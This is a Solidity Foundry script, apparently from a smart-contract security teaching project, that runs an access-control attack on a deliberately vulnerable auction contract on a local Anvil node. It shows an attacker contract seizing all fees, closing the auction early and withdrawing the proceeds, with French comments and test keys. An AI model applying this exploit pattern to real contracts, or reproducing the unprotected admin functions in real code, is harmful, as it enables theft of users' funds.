// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {Script, console} from "forge-std/Script.sol";
import {AdminAuction} from "../../src/auction/vulnerable/AdminAuction.sol";
import {AuctionHijacker, IAuctionAdmin} from "../../src/attackers/AuctionHijacker.sol";

/// Demo live sur Anvil : forge script script/attacks/AccessControlAttack.s.sol --rpc-url http://127.0.0.1:8545 --broadcast
contract AccessControlAttackScript is Script {
    uint256 constant SELLER_PK = 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80;
    uint256 constant HONEST_PK = 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d;
    uint256 constant ATTACKER_PK = 0x5de4111afa1a4b94908f83103eb1f1706367c2e68ca870fc3fb9a804cdab365a;

    function run() external {
        // 1. Le vendeur deploie et cree une enchere (reserve 1 ETH)
        vm.startBroadcast(SELLER_PK);
        AdminAuction auction = new AdminAuction();
        uint256 id = auction.createAuction("Tableau", 1 ether, 1 days);
        vm.stopBroadcast();

        // 2. Un encherisseur honnete remporte a 10 ETH
        vm.startBroadcast(HONEST_PK);
        auction.bid{value: 10 ether}(id);
        vm.stopBroadcast();

        // 3. L'attaquant detourne 100 % des frais, cloture, et encaisse
        vm.startBroadcast(ATTACKER_PK);
        AuctionHijacker hijacker = new AuctionHijacker(IAuctionAdmin(address(auction)));
        hijacker.stealFees();
        hijacker.endAuctionNow(id);
        hijacker.withdraw();
        vm.stopBroadcast();

        console.log("Du au vendeur (wei)            :", auction.pendingReturns(vm.addr(SELLER_PK)));
        console.log("Butin de l'attaquant (wei)     :", address(hijacker).balance);
    }
}
